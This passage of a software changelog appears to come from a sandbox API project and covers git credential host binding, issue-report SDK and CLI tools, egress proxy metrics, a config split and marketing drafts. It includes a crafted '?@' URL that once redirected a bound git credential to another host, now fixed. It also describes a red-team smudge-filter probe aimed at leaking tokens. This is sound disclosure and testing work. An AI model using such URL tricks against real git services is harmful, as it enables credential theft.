- B55 follow-up (integration). `GET /v1/sandboxes/{id}/issues` now carries the unknown-query guard like every other GET route, so a query parameter it does not know is refused instead of ignored. Caught by `tests/test_unknown_query_params_r36.py` on the merged tree.
- Added, B87 (server half, optional field, not breaking, lane W3-N1). `GitCredential` (`src/sandfort/api/schemas/toolbox_git.py`) gains the optional `allowed_host`, `host` or `host:port`, ASCII only, at most 255 characters, with no scheme, userinfo, path or whitespace and a port from 1 to 65535. A malformed value answers 422 `VALIDATION_ERROR` located at `credential.allowed_host` (type `git_allowed_host`, or `string_too_long` past 255 characters). When it is set and the clone `url`, or the push or pull `remote_url`, names another host or port, the request model answers 422 `VALIDATION_ERROR` located at `credential.allowed_host` (type `git_allowed_host_mismatch`) before anything runs in the sandbox, and the answer echoes neither the token nor the url. The comparison lives in `src/sandfort/toolbox/git_url_policy.py` (`is_allowed_host`, `allowed_host_matches`): both sides are lowercased and lose the url scheme's default port (80 for http, 443 for https), so `GIT.example.com` and `git.example.com:443` match `https://git.example.com/r.git` and `git.example.com:8443` does not. It fails closed: a url whose authority is not ASCII, holds a backslash or a second `@`, or is scp-like (`user@host:path`) never matches. The shape is the one both SDKs check since W2-M2, so every value they send is accepted. Without the field nothing changes. `git_credentials.py` is not edited, because the helper takes only the username and the token.
- B97b-2 (docs, not breaking). The OpenAPI texts now describe the two-step credentialed pull of round 115. The `remote_url` and `branch` field texts (`src/sandfort/api/schemas/toolbox_git.py`) and the pull route text (`src/sandfort/api/openapi_descriptions.py`) say that the fetch runs under the helper and the merge or rebase runs after the helper is removed (`branch.<current>.rebase` before `pull.rebase`, then `pull.ff`), that a diverged history with none of these keys set answers 409 with `exit_code` 128 after the fetch has run, and that `filter.*` commands and the Git LFS smudge run without the credential. The old wording "with the credential in reach" is gone from the spec. `docs/security.md` "What the binding does not cover" says the same, and a new `credential.allowed_host` paragraph sits under "Push and pull are bound to the caller's url". The pinned text tests follow: `tests/test_git_binding_texts_r110.py` (no old wording, the two-step wording in the field text, the route text and the committed spec) and `tests/test_git_binding_texts_r113.py` (the security doc paragraphs). `tests/test_toolbox_git_refs_r112.py` now expects exactly `git fetch` as the credentialed exec of a pull, with no `git pull` and no `GIT_ASKPASS` on any git exec after it.
- Fixed, B69 (closed). The `filter_smudge` probe, the one red-team case that still leaked at the end of round 110, now has its own real-git test in `tests/test_toolbox_git_redteam_r110.py`: a `filter.spy.smudge` command planted in the repository config and applied by a server-side `.gitattributes` runs during a credentialed pull (the file is checked out through it) and gets no token from the helper, and the evil server sees no request. It passes on the round 115 split (B97b), so no code change was needed and there was no xfail to drop.
- The exported spec `openapi/sandfort.v1.json` and its copies `site/docs/openapi.json` and `site/docs/openapi.json.sha256` are regenerated for B87 and B97b-2 (still 94 operations on 72 paths). The docs site pages are not rebuilt in this lane.
- Tests first for B87: `tests/test_toolbox_git_allowed_host_b87.py` (clone, push and pull with another host, another port, a host in the path or as a prefix answer 422 at `credential.allowed_host` with no exec and no token in the body, the same host in any case or with the default port runs, an absent or null field behaves as before, malformed values and a non-string answer 422 on the field with no exec, the pure rules table, and the generated and committed spec list `allowed_host` as optional).
- (BREAKING, narrow) Fixed, review of B87 (lane W3-N1). A push or pull `remote_url` with an `@` after a `?` or `#` before the first `/` (`https://git.example.com?@other.example/r.git`) passed the `credential.allowed_host` check as `git.example.com`, while git was given `https://other.example/r.git` with the credential helper bound to that url. `strip_userinfo` (`src/sandfort/toolbox/git_credentials.py`) read the userinfo up to the last `@` before the first `/`. It now ends the userinfo at the first `/`, `?` or `#`, where git, curl and `git_url_policy` end the authority, so the url git is given names the host the check read. `redact` keeps its wider reach, because scrubbing too much is the safe side. `allowed_host_matches` (`src/sandfort/toolbox/git_url_policy.py`) also fails closed on such a url, so clone, push and pull with `allowed_host` set answer 422 at `credential.allowed_host` before anything runs. Without `allowed_host` such a push or pull now reaches git with the url as written, and the remote check answers 422 on `remote_url` unless the repository's remote names that same url. The audit row of a clone records such a url as written instead of the other host. Tests: `tests/test_toolbox_git_allowed_host_b87.py` (the pure rule, `strip_userinfo`, 422 with no exec for clone, push and pull, and no exec argv or stdin naming the other host without `allowed_host`). Migration: a caller that relied on `?@` or `#@` to reach another host writes that host in the authority instead.
- B73 (BREAKING). Webhook create and PATCH answer 422 for an event_types entry that matches no emitted event type (for example snapshot.*, sandbox.auto_stopped, volume.created). `POST /v1/webhooks` and `PATCH /v1/webhooks/{id}` now check each entry of `event_types` with `admits_any_emitted` from `src/sandfort/services/emitted_events.py`, which applies the dispatcher's rule to the six types the server emits (`sandbox.created`, `sandbox.started`, `sandbox.stopped`, `sandbox.deleted`, `sandbox.error` and `sandbox.issue_reported`). A dead entry answers 422 `VALIDATION_ERROR` on `event_types`, and the message names every dead entry once. An empty list, `*`, `sandbox.*` and the six exact names stay valid. An endpoint stored before the rule keeps its filter and keeps working, and a PATCH that does not send `event_types` is not checked. The check is a validator in `src/sandfort/api/schemas/webhooks.py`, so no field description changes and `openapi/sandfort.v1.json` is byte-identical. Tests first: `tests/test_webhook_filter_emitted_b73.py`.
- Migration (B73). Remove the entries that match no emitted type or use `sandbox.*` or an exact emitted name. Stored endpoints keep working.
- Docs (B73, B55, lane W3-N2). The sentence that a filter for an unemitted type is accepted and matches nothing is replaced by the 422 rule in `docs/governance.md`, `docs/connect-guide.md` and the pilot connect guide, and `docs/architecture.md` and `docs/audit-for-reviewers.md` list six emitted types. `docs/governance.md` has a new section `## Issue reports` (routes and scopes, fields, which sandboxes, the hourly limits and the 24 hour duplicate rule, redaction and its limits, the audit action `sandbox.issue_reported`, the webhook event and its five key payload, and that the text is untrusted and a report records a problem without fixing it). The docstrings of `client.webhooks.create` and `update` in the Python and TypeScript SDKs state the 422 rule. `tests/test_client_docs_r110.py` pins the new sentences.
- Added, B55 Python SDK and CLI (B55.4a, B55.4c, additive, lane W3-N3). `sandbox.issues` on `Sandbox` and `AsyncSandbox` (new `sdk/python/src/sandfort_sdk/issues.py`) calls the issue report routes of the server. `sandbox.issues.report(category, summary, detail='')` returns a frozen `IssueReport` (`id`, `sandbox_id`, `category`, `summary`, `detail`, `redacted`, `sha256`, `created_at`, `duplicate`) and `sandbox.issues.list()` returns a tuple of them, newest first. `duplicate` is true when the server answered 200 with an earlier identical report. A 429 raises the existing `RateLimited` with `retry_after_s` and `retry_after_header_s` kept, and a 404 raises `NotFound`. A category outside `ISSUE_CATEGORIES`, an empty summary, a summary over 200 or a detail over 2000 characters (counted after NFC), or a refused control, bidi or invisible character raises `ValueError` before any request, and a text that is not a string raises `TypeError`. The text is sent in NFC. `IssueReport`, `ISSUE_CATEGORIES`, `Issues` and `AsyncIssues` are exported from `sandfort_sdk`, and `sdk/python/README.md` has an "Issue reports" section. The server still redacts secrets it recognises on a best-effort basis and may refuse a text with 422 once the markers make it too long.
- Added, B55 CLI (lane W3-N3). `sandfort sandbox report-issue <sandbox> --category C --summary S [--detail D]` files a report and prints its id, or with `--json` the whole object. An identical report filed in the last 24 hours prints the earlier id and a note on stderr. `sandfort sandbox issues <sandbox>` prints a table of the reports, newest first, or a json list with `--json`. Every value that comes back came from code in the sandbox and goes through the sanitiser, so an escape sequence never reaches the terminal raw. An empty sandbox name, an unknown category or a text the SDK refuses is a usage error (exit 2) before any request. A 429 prints the `RATE_LIMITED` line with a hint that reads `retry in N s` when the server sent `Retry-After`, otherwise `retry later` (under `--json` the hint is `error.hint`), and exits 1. The new commands are listed after `brief` and before `resize` in `sandfort sandbox --help`. New `cli/src/sandfort_cli/issues_cmd.py`.
- Tests first for B55.4a and B55.4c: `tests/test_sdk_issues_b55.py` (mock transport, sync and async: the exact body, 201 and 200, 429 with `retry_after`, 404, bad input with zero requests, the NFC bound, the listing order) and `tests/test_cli_issues_b55.py` (SDK stubs: the id, stable json, escapes never raw, rich markup shown literally, empty name, bad category, 429 hint). The `SANDBOX_COMMAND_ORDER` pin in `tests/test_cli_sandboxes_split_r108.py` gains `report-issue` and `issues`.
- B55 SDK and CLI review fixes (lane W3-N3, found by review, nothing shipped yet, so none of this is a change for an existing client). `sandfort sandbox report-issue` and `sandfort sandbox issues` now open their client with `max_retries=0`. A limited report answers 429 with a `Retry-After` of up to 3600 s and the default client waited up to 30 s and resent twice, so the user saw the hint after about 60 s and with a stale number, and three POSTs had been sent. The first 429 is now shown at once with one request. The default `Client` still resends a limited `sandbox.issues.report` twice, so a caller that wants the first 429 at once passes `max_retries=0`. A 429 on the sandbox lookup or on the listing no longer says that the report limit was reached (it says `rate limited; retry in N s`), the report limit wording stays for the report POST only. New `--summary-file PATH` and `--detail-file PATH` (`-` reads stdin) keep evidence that holds a secret out of argv, shell history and the process list. Each is exclusive with its plain option, only one of them may read stdin, the text is read as UTF-8 up to 65536 bytes with one final newline dropped, and a byte that is not UTF-8 or a refused character is a usage error (exit 2) that never echoes the text. `--summary` is now optional on the command line, one of `--summary` and `--summary-file` is required. In the Python SDK a summary that is only whitespace is no longer refused locally, because the server accepts it (`min_length=1`), only an empty summary raises `ValueError`. `IssueReport.from_payload` now raises `InvalidResponseError` for a field of the wrong type (a null summary, a string `redacted`) instead of turning it into `'None'` or `True`.
- Tests first for the W3-N3 review fixes: `tests/test_cli_issues_b55.py` (real transport with respx: a 429 with `Retry-After: 3000` makes one POST and one GET of the listing, wording per call, the file and stdin forms and their refusals) and `tests/test_sdk_issues_b55.py` (the invisible characters U+200B, U+FEFF, U+2060, U+2064 and the tag block, a whitespace summary is sent, a reply of the wrong type is refused).
- B55 (MCP, additive, next `sandfort-mcp` release, lane W3-N4). Two new MCP tools in `mcp_server/sandfort_mcp_issues.py`, so the server lists 19 tools instead of 17. `report_sandbox_issue(sandbox_id, category, summary, detail)` calls `sandbox.issues.report` and returns JSON with `id`, `category`, `redacted`, `sha256` and `duplicate`. `list_sandbox_issues(sandbox_id)` calls `sandbox.issues.list` and returns JSON, newest first, and is marked read-only (see the review fix line below for the shape). The report tool is marked not destructive. The tool description says the report records a problem for the operator and does not fix it, and that the text is redacted best-effort. The text an agent wrote travels only inside JSON values and never in a tool description. A 404, a 422 or a 429 comes back as one `error: ...` line and never raises, and the 429 line gives the seconds to wait. An installed `sandfort-sdk` without `sandfort_sdk.issues` gets the fixed line `error: this sandfort-sdk has no issue reports; upgrade it`. `mcp_server/pyproject.toml` lists the new module in `py-modules`, and the version stays 0.1.2. Tests first: `tests/test_mcp_issues_b55.py` (21 tests with a stub client), and the tool counts in `tests/test_mcp_server_r92.py` and `tests/test_mcp_annotations_g18.py` went from 17 to 19 (RED before the code).
- B55 (MCP, lane W3-N4, review fixes, same unreleased `sandfort-mcp`). `list_sandbox_issues` now returns a JSON object `{"reports": [...], "truncated": bool}` instead of a bare list, because a listing holds up to 200 agent-written reports and one result could reach about 5.3 MB when the text is emoji. The rows stay newest first and the answer stops before it passes 1 MiB (`MAX_DOWNLOAD_BYTES`), with `truncated` true when the oldest rows were left out. The list tool has not been released, so no released client sees the old shape. The `report_sandbox_issue` description and `mcp_server/README.md` now say that an SDK release that resends a call after a 429 can make the rate-limit answer take up to about a minute (two resends, each capped at 30 s). The cause is in `sandfort_sdk.issues` (lane W3-N3), where `Issues.report` should send its POST with no resend on `RATE_LIMITED`. That change is not made in this lane. Tests: `tests/test_mcp_issues_b55.py` adds the cap with 200 maximum-length emoji rows, the whole listing under the cap, a check that every `sandfort_mcp*.py` module is listed in `py-modules` of `mcp_server/pyproject.toml` (the file is outside this lane's allowed files, and the version stays 0.1.2), and a real-transport test that is marked xfail until N3 stops the resend.
- Added, B55 TypeScript client (B55.4b, additive, no version bump). `sandbox.issues` is new on the `Sandbox` handle (`sdk/typescript/src/issues.ts`, `sdk/typescript/src/sandbox.ts`). `await sandbox.issues.report({ category, summary, detail })` sends `POST /v1/sandboxes/{id}/issues` and resolves with an `IssueReport` (`id`, `sandboxId`, `category`, `summary`, `detail`, `redacted`, `sha256`, `createdAt` and `duplicate`, which is true when the server answered 200 for an identical report of the last 24 hours). `await sandbox.issues.list()` sends `GET /v1/sandboxes/{id}/issues` and resolves with the newest 200 reports, newest first, each with `duplicate` false. `ISSUE_CATEGORIES` (`isolation_escape`, `network_policy`, `credential_exposure`, `resource_limit`, `audit_gap`, `other`) and the types `IssueCategory`, `IssueReport`, `Issues` and `ReportIssueOptions` are exported from the package entry point. A bad category, an empty or blank summary, a summary over 200 or a detail over 2000 characters (counted after NFC, in characters, as the server counts) and a control character other than newline and tab, a bidi control or an invisible character raise `ValidationError` before any request, and no message quotes the text or the rejected category. A 429 raises the existing `RateLimited` with `retryAfterS`, and `report` is sent once whatever `retries` says, like every POST without an idempotency key. The text of a report is untrusted and redacted on a best-effort basis by the server, and a report records a problem and does not fix it. The sandbox id goes through the same path segment guard as every other call. Migration: none. Tests first: `sdk/typescript/tests/issues.test.ts` (body and path, 201 and 200, 429 with `retryAfterS`, refusals with no fetch call, list parsing, no text in any message), the issues cases in `sdk/typescript/tests/path-segments.test.ts` and `ISSUE_CATEGORIES` in `sdk/typescript/tests/scaffold.test.ts`. The `sdk/typescript/README.md` gets an "Issue reports" section.
- B55 TypeScript client review fixes (W3-N5, additive, tighter refusal, no version bump). `sandbox.issues.report` now refuses a summary that is only white space (for example spaces or an ideographic space) with `ValidationError` before any request, the same as the Python SDK. The server only rejects an empty string, so before this fix such a summary was accepted and wrote an audit row, and the same input failed locally in one SDK and succeeded in the other. A detail of white space is still accepted and sent unchanged, and a summary with text between spaces is sent unchanged. Migration: none for any report that has text in the summary. A caller that sent a blank summary must now send text. Tests: `sdk/typescript/tests/issues.test.ts` pins the blank cases and the refused characters U+200E, U+200F, U+2029 and the embedding controls U+202A, U+202B and U+202D, which no case covered before. `sdk/typescript/tests/path-segments.test.ts` no longer lists the report category as a path segment id and names the sandbox record test for the constructor guard it pins.
- Added, B13 (additive, no behaviour change for a client, nothing to migrate). The egress proxy counts the requests that the HTTP layer of a terminated tunnel refuses, in a third counter, `sandfort_egress_http_denied_total{reason}` (`src/sandfort/egress/metrics.py`). The `reason` label has exactly the eight log reasons of `src/sandfort/egress/http_rules.py` (`http_framing`, `http_target`, `http_upgrade`, `http_expect`, `http_proxy_authorization`, `http_method`, `name_mismatch`, `http_path`), so the counter has at most 8 series per proxy, and no sandbox id, host, method, path or header is a label. `http_bridge.serve_http` takes an optional `metrics` argument and counts each refusal once, where it already logged it. A head that h11 cannot parse, an oversize head and a fault in the host's answer are not rule refusals and are not counted. That includes a head that h11 refuses before the rules run, such as differing `Content-Length` headers, a non-ASCII method or target, or a missing or repeated `Host` header: it is answered 400 and counts nothing, and the guide says so. The new `http_bridge.counting(metrics)` builds the layer, and `EgressProxy.from_config` hands the bridge its own `EgressMetrics`, so the counter appears on the proxy's `/metrics` listener (`SANDFORT_EGRESS_METRICS_LISTEN`) and stays empty without `SANDFORT_EGRESS_TLS_SECRET`. What the layer forwards and refuses is unchanged. The reasons are not `reason_class` values and do not enter the per-sandbox tally, so `summary.NODE_LEVEL_CLASSES` stays `credential`, `method`, `cap_source` and `cap_global`. `docs/operations.md` lists the counter and its eight values. Tests first: `tests/test_egress_http_metrics_b13.py` drives each of the eight reasons through the bridge and checks that exactly its label rises by 1, that an allowed request, a malformed head and an oversize head count nothing, and that the label set equals the `http_rules` reasons. The catalog pin in `tests/test_egress_metrics_b21.py` now lists three counters, `tests/test_egress_summary_b5.py` pins the node-level set, and the layer pin in `tests/test_egress_tunnels_terminated_b13.py` follows the new wiring, and the line pin of `proxy.py` in `tests/test_egress_proxy_room_b13.py` rises from 371 to 374 (the 380 limit is unchanged).
- Internal (B47, config split part 2, lane W3-N8, no behaviour change, nothing for a client to migrate). `src/sandfort/config.py` was 979 lines and is now 751. Three groups of constants and sub-validators moved, byte for byte, into new modules that never import `sandfort.config`. `src/sandfort/config_egress.py` (75 lines) holds the `DEFAULT_EGRESS_*` values, the egress token TTL bounds, `EgressLimits` and `egress_limits_from`. `src/sandfort/config_auth.py` (132 lines) holds the session, routing, metrics token and audit key checks (`_check_session_settings`, `_check_routing_settings`, `audit_chain_key_from`, `metrics_token_from`, `audit_signing_key_from`, `audit_signer_of`, `audit_chain_accept_unkeyed_from`) with their constants and the boolean words. `src/sandfort/config_runtime.py` (140 lines) holds the tier, preview URL, cgroup parent, build network, runc version and registry allowlist checks (`check_tier_families`, `_isolation_settings`, `_check_public_preview_url`, `parse_allowed_registries`) with their constants. `sandfort.config` stays the public facade: `Settings`, `Settings.from_env` and every public name keep working from `sandfort.config` as the same objects. Every `Settings` field keeps its name, default, environment variable and validation, and every error text is unchanged. Only `re`, `urlsplit` and `Callable`, which `config.py` merely imported, are no longer attributes of it.
- Tests first: `tests/test_config_split_b47.py` (every public name captured before the split is still importable from `sandfort.config`, each moved name is the same object in `sandfort.config` and in its module, the moved definitions are gone from `config.py`, an AST check finds no `sandfort.config` import in the three new modules, line ceilings of under 400 for each new module and at most 800 for `config.py`, `Settings.from_env` on a fixed environment equals a golden dict field by field, and ten invalid values raise the exact texts copied from the tree before the split). `CONFIG_LINE_LIMIT` in `tests/test_egress_tls_secret_settings_b13.py` is now 761, the new size plus 10.
- Docs (site, lane W3-N9, no behaviour change, nothing shipped to clients). `site/compare.html` gets an OpenShell column next to Sandfort, E2B, Daytona and OpenSandbox (title, description, table, a new source block `[S1]` to `[S4]` and the requirement notes). Every OpenShell cell carries a source link and the check date 2026-12-02, taken from the README, the support matrix, the authentication, configuration and OCSF export pages and the GitHub API fields of `ai-openshell/openshell`, read as raw text, and from the CNCF Sandbox projects page. The page states what each project documents and ranks nothing: it says the Sandfort `container` tier shares the host kernel and `gvisor` is a user-space kernel, not a hardware boundary, that Sandfort hands any credential sent into a sandbox to the code running there while credential injection is still in development, and that the Sandfort audit chain is tamper-evident only with `SANDFORT_AUDIT_CHAIN_KEY` set. The intro's list of things the page does not compare now says cost, speed and "which is better" (the honest list still says prices are not compared), and `site/llms.txt` names the fifth project in its comparison line. `context/positioning.md` section 6 gets a 2026-12-02 supplement: the latest OpenShell release is `v0.1.11`, the support matrix confirms a libkrun MicroVM runtime, and the OCSF log is off unless configured and documented as best-effort.
- Docs (site, lane W3-N9, review fixes, no behaviour change). The OpenShell governance cell of `site/compare.html` no longer calls their audit log not like-for-like with the Sandfort chain. The OCSF export page they publish has a "Gateway Mutation Records" section, so the cell now says that, when enabled, the gateway log records an API Activity event for each write call, authorization denials and authentication events, and keeps the true parts (off unless configured, best-effort, no hash chain or verify command found in the pages read). The authentication line lists the documented modes (mTLS, OIDC, Edge JWT for cloud gateways, a plaintext mode for local setups) instead of only mTLS or OIDC, and source `[S4]` carries the mutation records quote. In the plain Docker host requirement the OpenSandbox facts about per-tenant keys and the planned agent audit trail are attributed to OpenSandbox again, and the repeated `SANDFORT_AUDIT_CHAIN_KEY` sentence is dropped. `context/positioning.md` section 6 gets the same two corrections. Four tests in `tests/test_compare_page.py` pin them.
- Docs (site, G7 hero part, lane W3-N10, internal, nothing deployed). The h1 of `site/index.html` is now the main message of `context/positioning.md` section 1, "Sandboxes for AI-generated code, with governance your security team can verify." The former h1, "The sandbox API you'd use in the cloud, running on infrastructure you control.", is kept word for word as the subtitle under it (new `hero-sub` paragraph and a `nb` rule that keeps "AI-generated" on one line at phone width). The meta description and the og description now name the per-organization audit hash chain, quotas and roles, and still say invite-only hosted beta first, then self-hosted. No price, no isolation comparison and no new number is added, and the page counts (94 HTTP operations on 72 paths) are unchanged. New draft `marketing/content/hero-m1-m3-2026-12.md` holds messages M1 to M3 with a source path for every claim and the limit that must stay in the same text: `audit-verify` exits 3 on a broken chain (`src/sandfort/admin_cli.py`), the hash is HMAC-SHA256 only with `SANDFORT_AUDIT_CHAIN_KEY` and `prod` refuses an unkeyed start unless `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED=true` is set (`src/sandfort/preflight.py`), and the isolation tier is chosen per sandbox with gVisor described as a user-space kernel whose process cap is per uid (`docs/isolation-tiers.md`). Nothing to migrate.
- Docs (site, G7 hero part, lane W3-N10, review fix, internal, nothing deployed). The M2 text in `marketing/content/hero-m1-m3-2026-12.md` no longer says that `audit-verify` catches every removed row. Plain `audit-verify` exits 3 on a changed or reordered row and on a row removed from the middle of the chain, because verification seeds from the first stored row's `prev_hash` and compares each row only with the one before it (`src/sandfort/services/audit_chain.py`). Rows removed from the oldest end are accepted by design (retention), and rows cut from the newest end are caught only with `audit-verify --head` and the signed head lines of an earlier export (`src/sandfort/admin_cli.py`). The draft now says so in the message, in the claim list and in a new Limit line. New `tests/test_hero_m2_audit_claims.py` keeps the draft from claiming more than the code proves. No product behaviour changes, nothing to migrate.
- Docs (internal, lane W3-N11, drafts only, nothing posted or scheduled, no code change and nothing shipped to clients). Four LinkedIn drafts for January 2027 in `marketing/social/posts/` (`post-09-security-review-access.md`, `post-10-platform-secrets.md`, `post-11-what-sandfort-does-not-do.md`, `post-12-evaluation-instance.md`) replace the stale source text of posts 9 to 12 in `marketing/launch/drafts/linkedin-posts.md`. Each file names the source path of every claim. The rows `li-p09` to `li-p12` in `marketing/social/raspored.csv` change from `not-written` to the new status `draft-ready` with the file path and link, and the pause from 2026-12-24 to 2027-01-07 is unchanged. `marketing/social/pripremi_raspored.py` accepts `draft-ready` and runs its text checks on those rows (two set entries, no other change). New `marketing/launch/drafts/x-correction-2026-12.md` holds an X correction reply under post 8 and one short egress post, because post 8 still says "hostnames only, set at create" and since egress v2 the allowlist is replaced on a running sandbox with a PATCH. Not approved by the owner.
- Docs (internal, lane W3-N11, review fixes, drafts only, nothing posted or scheduled, no code change and nothing shipped to clients). Post 9 no longer says every authenticated route needs exactly one scope, because `GET /v1/auth/whoami` answers any valid key (`src/sandfort/api/routes/whoami.py`, `tests/test_whoami_r109.py`), and it drops the label pair limit, which is not in `context/metrics-snapshot.md`. Post 11 no longer says Sandfort is not a fit for hardware virtualization, which the `microvm` tier provides, and names the real limit, that the tier has been measured only on the hosted beta's nested KVM. The docstring of `marketing/social/pripremi_raspored.py` lists `draft-ready` among the statuses with text checks (the lane touched that file outside its list, and `draft-ready` rows now also need `time_local` and may not sit in the pause). The header of `marketing/launch/drafts/x-correction-2026-12.md` says it supersedes the older reply and that `x-thread.md` is not yet updated. New `tests/test_marketing_posts_r116_fix.py` pins these claims.
- Docs (internal, G18-0, G18-4 and G18-7, lane W3-N12, files only, nothing sent, posted or submitted, no code change). `marketing/launch/status-2026-11-27.md` and the owner wait list in `context/backlog-2026-12.md` now carry the channel state read on 2026-12-02. The sandfort-mcp mirror holds 0.1.2 with 17 tools (`6a99c9d`), but the Glama page still lists 14 tool names, so it is not yet counted as showing 17. The official MCP registry entry answers at 0.1.0 and the 0.1.2 publish waits for the owner. The mcprush entry is live at `https://mcprush.com/malinele/sandfort-mcp` (listed in `https://mcprush.com/sitemap-servers-2.xml`, lastmod 2026-11-30, read 2026-12-02). The page itself answers 403 to automated clients, so the owner opens it once in a browser. The Umami host answers 200 (`328b357a`). PR #57 on `restyler/awesome-sandbox` was closed on 2026-11-27 and PR #64 on `tizkovatereza/awesome-ai-sandboxes` is open with a conflict. New drafts `marketing/launch/drafts/console-dev-mail.md` (the quickstart URL answers 200) and `marketing/launch/drafts/alternativeto.md` (per-field text, Self-Hosted and Linux, no amounts, no access-model mention). New `marketing/distribution-measurements-2026-12.md` holds the baseline table with a date and a command for every number, and marks the Umami and Search Console columns as owner-only.
- Tests (B127, tests only, no behaviour change, nothing shipped). The open real-git-lfs check of rounds 113 and 115 now exists as `tests/test_docker_git_lfs_b127.py` and `tests/dockerfiles/git-lfs/Dockerfile` (python:3.12-slim with apt git and git-lfs, built once with `docker build -t sandfort-test-git-lfs:local tests/dockerfiles/git-lfs`, the image name can be changed with `SANDFORT_TEST_LFS_IMAGE`). The first test clones a private repository through the API into a real sandbox, switches the LFS filter on in the clone with `git lfs install --local --skip-repo`, publishes a commit with a pointer file, and pulls with a credential through the API. The host server answers the LFS endpoint (`<path>/info/lfs`) only to a request with the right basic credential and records every request it gets. The test asserts that the fetch carried the credential and that `FETCH_HEAD` is the pushed commit, that the smudge did reach the LFS endpoint and that no request to it carried an `Authorization` header, that the pull answers 409 with git's error (`git pull failed`, a `Smudge error` text from git-lfs) with no token in the answer, and that no askpass helper is left. A control test gives the sandbox its own `GIT_ASKPASS` and shows that the same smudge downloads the object, so the endpoint does serve a credentialed request. Observed on git-lfs 3.3.0 (Debian bookworm), the behaviour is the one `docs/security.md` describes for round 115, so no doc changed. The test skips, never builds or pulls, when there is no Docker daemon or the image tag is absent. Checked by mutation, each mutant fails the first test: the credentialed single `git pull` back in `toolbox.git` (the pull answers 200, which also shows that a pull with the helper in reach did reach the LFS endpoint with the credential), a public LFS endpoint, a recorder that never sees the header, and a clone without the LFS filter.
- B13 phase 1a, CLI part (additive, nothing to migrate). `sandfort sandbox create` and `sandfort sandbox egress set` take a repeatable `--egress-tls-host SPEC`, where SPEC is `HOST[;methods=GET,POST][;paths=/v1/,/v2/]`. Each value is parsed in the new `cli/src/sandfort_cli/egress_tls_spec.py` into one `EgressTlsRule` and sent as `egress_tls`. On create the rules go with the create request, and the host of every rule must also be an entry of `--egress`, which the server checks. On `egress set` the option replaces the TLS rules and every rule host must be an entry of the allowlist. Alone it sends a PATCH with `egress_tls` and nothing else. Together with `--allow` it sends one PATCH with both `egress_allowlist` and `egress_tls`. With `--deny-all` it is a usage error (exit 2), because no host can stay in an empty allowlist. The new `--no-egress-tls-hosts` sends `egress_tls: []` and may be combined with `--allow` and `--deny-all`, so `egress set SID --deny-all --no-egress-tls-hosts` sends `{egress_allowlist: [], egress_tls: []}` in one request. Without it, `--deny-all` on a sandbox that has TLS rules is answered by the server with 422. Methods must be upper-case, one of GET, HEAD, POST, PUT, PATCH, DELETE or OPTIONS, and every path prefix starts with `/`. An empty value, a scheme or a path in the host, whitespace, an unknown key, a repeated key, an empty list entry, a lower-case or unknown method, a path without a leading `/` and a host named twice are usage errors (exit 2) before any request is sent. The help text says what the server does today: a proxy that does not terminate TLS refuses these hosts with 403 (see `docs/operations.md`). Termination is not on for the hosted beta, and a create with `egress_tls` is answered with 409 while the api has no TLS secret. The SDK, API, MCP and briefing texts are unchanged.
- Tests first: `tests/test_cli_egress_tls_b13.py` (a bare host, methods and paths in either key order, a repeated flag, no flag sends no `egress_tls`, the PATCH body of `egress set`, the refusal next to `--allow` and `--deny-all`, 18 bad values each on create and on `egress set` with exit 2 and zero requests, a duplicate host, the parser on its own, and the help texts with `403` and without `terminates TLS for`).
- Review fix for the B13 phase 1a CLI part (additive, nothing to migrate). `sandfort sandbox egress set` could not send the two changes the server needs to move a sandbox off a TLS rule, because it refused `--egress-tls-host` next to `--allow` and had no way to send `egress_tls: []`. It now sends the allowlist and the rules in one PATCH when both are given, and the new `--no-egress-tls-hosts` clears the rules (see the entry above). Passing both `--egress-tls-host` and `--no-egress-tls-hosts` is a usage error. A host that is not a plain name is now refused before any request: the check accepts only letters, digits, dots, hyphens and underscores (the characters the egress proxy accepts in a CONNECT name, at most 253), so userinfo (`user:token@host`), a port, `?`, `#`, control and zero-width characters and non-ASCII text are exit 2. The error text never echoes such a value, so a token typed into the host does not appear in the output. Tests first: new cases in `tests/test_cli_egress_tls_b13.py` for the combined and the clearing bodies and for the extra bad hosts (26 failed before the change).
- Internal (B101c, file size ratchet, B47 policy, no behaviour change, nothing shipped to clients). The rule "every file under 400 lines" is now enforced for the files that predate it. New `scripts/file_size_allowlist.py` (standard library only) lists the git-tracked `*.py`, `*.ts` and `*.sh` files outside `site/` and `node_modules` that are over 400 lines. `--check` (the default) prints every violation and exits 1, and writes nothing. `--write` regenerates `tests/file_size_allowlist.json` from the current tree, so the result depends only on the tree, entries at or below 400 lines are dropped, and the keys are sorted. Once the file exists, `--write` refuses to add a file or raise a count unless `--allow-growth` is given. `tests/file_size_allowlist.json` records 209 files with their line counts. The ratchet does not measure the paths in the `EXCLUDES` list of `scripts/export_public.sh`, which it reads at run time, because the allowlist ships in the public tree and may not name paths the export leaves out. The public tree has no such script and no such paths, so nothing extra is skipped there. Decision: B101c is the ratchet, not an amendment of the rule. A listed file may shrink but not grow, and a new file over 400 lines fails. Tests first: `tests/test_file_size_ratchet.py` runs the script against throwaway git repos (a new 401-line file fails, a listed file one line longer fails, a listed file that shrank passes, an unlisted 400-line file passes, `--check` writes nothing, `--write` is deterministic and refuses growth) and then checks the real repository. `AGENTS.md` gets one sentence under Coding Conventions. The failure message names the regenerate command `.venv/bin/python scripts/file_size_allowlist.py --write`.

#### Round 115 (after tag v0.1.0-beta.96)
- B13-1b (credential injection phase 1b, `docs/credential-injection-design.md` section 4.2, no behaviour change on a running deployment). New `SANDFORT_EGRESS_TLS_SECRET`, the separate secret behind the per-sandbox TLS CA. It is parsed in the new `src/sandfort/egress/tls_secret.py` (`parse_tls_secret`, `egress_secrets_from`, `MIN_TLS_SECRET_CHARS` 32; the module imports nothing from `sandfort`): empty or unset means off, a set value must be at least 32 printable ASCII characters (no space, no control character) and differ from `SANDFORT_EGRESS_SECRET`, and an error names the variable and never the value. `Settings.egress_tls_secret`, `ProxyConfig.tls_secret` and `EgressReminting.tls_secret` carry it, all with `repr=False`, and `wiring.egress_reminting` passes it. The `SANDFORT_EGRESS_SECRET` length check moved into `egress_secrets_from` with the same message text, so `src/sandfort/config.py` does not grow (a test pins it at 1084 lines or fewer). The proxy never exits for a missing TLS secret, and nothing reads the value yet: no create gate, no termination. `docs/operations.md` says where it goes (api, worker and job nodes, never a sandbox workload) and that it must not be set on the egress proxy until phase 1h is released.
